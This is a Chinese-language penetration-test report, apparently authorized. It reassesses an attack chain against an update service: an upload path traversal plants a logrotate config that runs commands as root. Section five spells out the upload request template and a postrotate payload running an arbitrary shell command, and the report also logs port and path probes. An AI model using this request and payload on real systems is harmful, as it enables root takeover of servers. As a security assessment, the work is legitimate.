# R64_04 · 完整攻击链重估

> 本文件推翻 R63 给 C-1 挂的"**已否证**"标签。
> 理由不是"我又想到一种打法"，而是 R63 的否证**用了一个必要条件当成充分条件**：它证明了"www 写的文件不被 root logrotate 解析"，然后据此宣布整条链死掉。但这条链的写入方**不一定**是 www。

---

## 一、C-1 的五环

```
① 未认证写入        01 POST /api/upload/file，version 走 Path::join 丢弃前缀
        ↓
② 落点              /etc/logrotate.d/<name>.iec，内容 = 上传的字节
        ↓
③ 触发              cron.daily 跑 logrotate，include /etc/logrotate.d 读该文件
        ↓
④ 属主门            readConfigFile() 在 getuid()==0 时要求 st_uid==0 且 mode&0022==0
        ↓
⑤ 执行              postrotate → runScript() → execl("/bin/sh","sh","-c",script) as root
```

R63 的结论是"④ 断了，版本无关"。本轮逐环重查。

---

## 二、逐环定档

### 环 ① 未认证写入 · **修前成立，修后关闭**

修前 `upload/processor.rs:86-88`：

```rust
let file_name = format!("{}.iec", version);
let file_path = storage_path.join(&file_name);
```

`Path::join` 遇绝对路径丢弃累积前缀。`version` 过的是：

```rust
fn is_semver_version(version: &str) -> bool {
    version.contains('.') && version.split('.').count() == 3
}
```

**这里要修正 R63 的表述。** "任意目录写任意内容"过宽：修前约束是**恰好两个点号**或**纯数字**。`evidence/pathlab_run.txt` 自己就记了反例：

```
01-version  old  ACCEPT  "/data/ecupdate-linux/updateEC.1.2"  ESCAPE -> ...updateEC.1.2.iec   ← 2 个点，过
01-version  old  REJECT  "/etc/cron.d/x.1.2"                  格式校验拒绝                    ← 3 个点，拒
```

**但这个约束绕得过去。** 落点名是 `<version>.iec`，只要让**完整路径**恰好含两个点即可：

| 目标 | 点数 | 修前 | 结果 |
|---|---|---|---|
| `/etc/logrotate.d/x` | 1 | REJECT | 差一个点 |
| `/etc/logrotate.d/x.y` | 2 | **ACCEPT** | 落 `/etc/logrotate.d/x.y.iec` ✅ |
| `/etc/cron.d/x.y` | 2 | ACCEPT | 落 `x.y.iec`，但 cron.d **忽略带点的文件名** ❌ |
| `/root/.ssh/authorized_keys` | 1 | REJECT | — |
| `/root/.ssh/x.y` | 2 | ACCEPT | 落 `x.y.iec`，不是 authorized_keys ❌ |

所以"加一个点"这个技巧**只对 logrotate 有效**——因为 logrotate 的 `include <dir>` 读目录下**所有**文件，不看扩展名。cron.d 和 ssh 都不吃这一套。

**这一环是整条链最关键的地方，也是 R63 严重度高估/低估的交汇点**：V-63-09 不是"任意目录写"，但对 logrotate 这一个目标，它是完整可用的。

修后：`validate_version` 逐段校验字符集（无 `/`、无 `.`、无空段）+ `is_lexically_within` 兜底。运行时 B1/B2 均 400，`B_escape_artifacts=0`。

**档位：修前 A（源码 + pathlab 模型），修后 A（已关闭）。**

### 环 ② 落点 · **成立**

`/etc/logrotate.d/` 目录存在、可写（对 root）、无需预先创建任何东西 —— `save_file` 里的 `create_dir_all(parent)` 会处理，但目录本来就在。

**档位：A。**

### 环 ③ 触发 · **成立**

`/etc/logrotate.conf` 有 `include /etc/logrotate.d`。`readConfigPath()` 对目录的处理是 `readdir` 遍历，每个 entry 过 `checkFile()`：

- `checkFile()`（`config.c:671-692`）拒绝 `defTabooExts[]` 里的扩展名
- `defTabooExts[]`（`config.c:142-169`）内容为 `.dpkg-dist .dpkg-old .dpkg-new .dpkg-tmp .dpkg-bak .dpkg-del .rpmnew .rpmorig .rpmsave .rhn-cfg-tmp-* .disabled .swp .cfsaved .rhn-cfg-tmp-* .ucf-dist .ucf-new .ucf-old .rpmnew .rpmorig`
- **没有 `.iec`**

所以 `<name>.iec` 过 `checkFile()`。

触发时机：`/etc/cron.daily/logrotate`，每天一次。也可由 `logrotate.timer`（systemd 发行版）每小时触发。

**档位：A（源码），D（生产上 cron.daily 是否存在未验）。**

### 环 ④ 属主门 · **条件性，不是断点**

这是 R63 出错的地方。原文逻辑：

> `readConfigFile()` 在 `getuid()==0` 时要求配置文件 `st_uid==0` 且无组/其他写位，否则 `Ignoring ... file owner is wrong` ⇒ www 写的文件不被解析 ⇒ 与版本无关。

源码确实如此（master `config.c:1298-1304`；3.14.0 `c3140.c:967-975`）：

```c
if (getuid() == 0 && (sb.st_uid != 0 || (sb.st_mode & 0022) != 0)) {
    message(MESS_ERROR, "Ignoring %s because of bad file mode or owner\n", ...);
    return 1;
}
```

**但这段代码的前提是"写入方不是 root"。** 如果 01 进程以 root 运行，它 `persist` 出来的文件：

- `st_uid == 0` ✅（进程 euid 是 0）
- `st_mode == 0644` ✅（`file.rs:26` 显式 `set_mode(0o644)`，`0644 & 0022 == 0`）

**两道门全过。**

那 01 是不是 root？仓库里唯一的 systemd unit（`04_deployment_config/updateEC.service.vendor`）：

```ini
[Service]
Type=forking
WorkingDirectory=/data/ecupdate-linux
ExecStart=/data/ecupdate-linux/updateEC-service.sh start
Restart=on-failure
User=root
```

`User=root`。但 `Type=forking` + 一个 `updateEC-service.sh` 包装脚本 —— **包装脚本不在仓库里**，它完全可能 `su www -c ...` 降权。所以：

- "unit 声明 root" = 档 C
- "进程实际 euid" = **U（未知）**

这就是 **M1**。R63 把它列为未知项，却同时用"www 写的文件"去否证 ④ —— **两句话互相矛盾**：既然不知道 01 是不是 root，就不能假定它写出的文件属主是 www。

**档位：条件性。M1=root 时 ④ 通过；M1≠root 时 ④ 拦截。**

### 环 ⑤ 执行 · **成立（但依赖 ④）**

`postrotate` 的调用链：

- 调用点 `logrotate.c:2841-2871`，条件 `numRotated > 0`（至少有一个日志真的轮转了）
- `runScript()`（`logrotate.c:619-649`）：`fork` → `execl("/bin/sh", "sh", "-c", script, ...)`

**两个容易被当成缓解、实际不是的点，必须写清楚：**

**（a）在配置里写 `su` 不能降权。** `switch_user_back_permanently()`（`logrotate.c:280-287`）用的是**启动时**保存的 `save_euid`。cron.daily 以 root 启动 logrotate，`save_euid = 0`。所以即使配置写了 `su www www`，脚本仍然以 root 执行。

**（b）父目录权限检查不能拦。** `findNeedRotating()`（`logrotate.c:1497-1530`）会检查日志文件父目录的权限，但整段被 `(log->flags & LOG_FLAG_SU) == 0` 守卫 —— 攻击者在**自己的配置块**里写 `su root root`，这个检查直接跳过。

**档位：A。**

---

## 三、结论

| 环 | 修前 | 修后 | 档位 |
|---|---|---|---|
| ① 未认证写入 | 成立（2 点号约束可绕） | **已关闭** | A / A |
| ② 落点 | 成立 | 不适用 | A |
| ③ 触发 | 成立 | 不适用 | A |
| ④ 属主门 | **条件性**（M1=root 则通过） | 不适用 | C / U |
| ⑤ 执行 | 成立 | 不适用 | A |

**C-1 状态：未闭合，卡在 ①（修后）与 M1（修前）。**

- 对**已打补丁**的 01：环 ① 关闭，链断。
- 对**未打补丁**的 01：环 ① 成立；环 ④ 取决于 M1；环 ⑤ 成立。
- 无论打没打补丁：**入口没找到**。

**R63 的"已否证"应改为"未证 · 未否证"。** 这是本轮对 R63 最重要的一处修正，性质是**推理错误**，不是脚本错误：把"写入方是 www"这个未经证实的假设，当成了否证的前提。

---

## 四、入口这一环（唯一与所有未知量无关的断点）

C-1 要成立，攻击者得先能发那个 `POST /api/upload/file`。三条路：

### 4.1 直连 5098 · **不通（档 D）**

R63 用中继机（DigitalOcean sgp1，非本机 IP）做单次 TCP connect：

```
vantage=167.71.213.137
port 443  OPEN
port 80   OPEN
port 5098 closed_or_filtered
```

同 vantage 下 443/80 通、5098 不通 —— 这是**对照组**，不是"超时所以不知道"。日志：`evidence/r63_egress_probe.txt`。

### 4.2 HTTPS 443 反代 · **该路径没有反代到 01（档 D）**

R64 补的实测（2 个 GET，来自 `188.166.179.30`，非本机）：

```
--- control: 443 根路径 ---
code=200 bytes=138 type=text/html
<center><h1>404 Not Found</h1></center><hr><center>nginx</center>

--- probe: /api/get/projects ---
code=404 bytes=146 type=text/html
<center><h1>404 Not Found</h1></center><hr><center>nginx</center>
```

判据不是状态码（404 既可能是 nginx 也可能是应用），而是**响应体指纹**：

- actix 的错误响应是 `application/json`（`{"error":"缺少管理令牌"}`）
- nginx 自己的 404 是 146 字节 `text/html`

146 B + `text/html` + `nginx` 署名 ⇒ **请求根本没到应用**。

日志：`evidence/r64_https_probe.txt`（SHA-256 `7534e831…`）。

### 4.3 其余端口与路径 · **未知（档 E）**

- `468` / `1214` / `1314` 本轮**一个请求都没发**
- 443 上只探了 `/api/get/projects` 一条路径；若 nginx 配的是别的前缀（`/update/`、`/ec/`），本次观测覆盖不到
- 03 是否被反代，完全未知

**所以能说的是**：在两个 vantage、一条具体路径上，01 不可达。
**不能说的是**：01 在整个公网上不可达。

---

## 五、如果 M1 = root 且入口打开，链条长这样（条件性推演）

> 这一段是**条件性推演**，不是"已可利用"。前置：01 未打补丁、01 以 root 运行、能找到入口。

```
# 前提变量
TARGET   = <01 的 host:port>
PROJECT  = <任意已存在的项目名，字母数字_->
PAYLOAD  = <logrotate 配置文本>
```

```
# ① 写入：version 取 /etc/logrotate.d/<n>.<m>，恰好两个点号
POST /api/upload/file
Content-Type: multipart/form-data

projectName=<PROJECT>
version=/etc/logrotate.d/zz.aa
md5=<PAYLOAD 的 md5，32 位十六进制>
confirmReplace=true
iecFile=@payload.bin
```

落盘：`/etc/logrotate.d/zz.aa.iec`，属主 = 01 的 euid，mode 0644。

`payload.bin` 内容（`/var/log/syslog` 每天必然轮转，保证 `numRotated > 0`）：

```
/var/log/syslog {
    daily
    rotate 1
    su root root
    postrotate
        /bin/sh -c '<任意命令>'
    endscript
}
```

```
# ③ 等 cron.daily（或 logrotate.timer）
# ⑤ postrotate 以 root 执行
```

**为什么 `su root root` 要写**：跳过 `findNeedRotating` 的父目录权限检查（`logrotate.c:1497-1530` 的 `LOG_FLAG_SU` 守卫）。
**为什么写 `su` 也不会降权**：`switch_user_back_permanently()` 用的是启动时的 `save_euid`=0（`logrotate.c:280-287`）。

**这条链的两个前提，一个都没闭合：**

| 前提 | 状态 | 依据 |
|---|---|---|
| 01 以 root 运行（M1） | **未知** | 仓库 unit 写 `User=root`（档 C），但 `Type=forking` + 包装脚本可能降权 |
| 能发那个 POST | **未找到** | 5098 不通（D）、443 该路径不反代（D），其余未测（E） |

**闭环数：0。**

---

## 六、另外四条进机通道（沿用 R63 结论，本轮未重新验证）

| 通道 | 状态 | 断点 |
|---|---|---|
| `momo_qc1` 上传接口 | 403 | 需要有效会话 |
| `JWT_SECRET` 伪造 | 已轮换 | 密钥变更，旧值失效 |
| SSH | 公钥-only | 无可用私钥 |
| 宝塔面板 | 需机内 `admin_path` | 面板入口路径未知 |

这四条本轮**一个请求都没发**，状态沿用 R63。要重验需要重新授权并重新建中继机。

---

## 七、这一轮我改了什么结论

| 项 | R63 | R64 | 原因 |
|---|---|---|---|
| C-1 状态 | 已否证 · 两个独立断点 | **未闭合 · 卡 M1 与入口** | ④ 的否证依赖"写入方是 www"，未经证实 |
| ④ 属主门 | A（否证） | **条件性** | 01 若为 root，文件属主即 root，两道门全过 |
| V-63-09 描述 | 任意目录写任意内容 | **恰好两个点号的绝对路径** | `is_semver_version` 要求 `split('.').count()==3`；pathlab 第 11 行有反例 |
| 环 ① 修后 | 已修 | 已修（**运行时验证**） | B1/B2 → 400，`B_escape_artifacts=0` |

第 3 条是缩小、第 1 条是放大。两条都朝"更准确"的方向，不是朝"更好看"的方向 —— 缩小的那条让我少了一条"严重"级结论的适用范围，放大的那条让我多了一条未闭合的链。
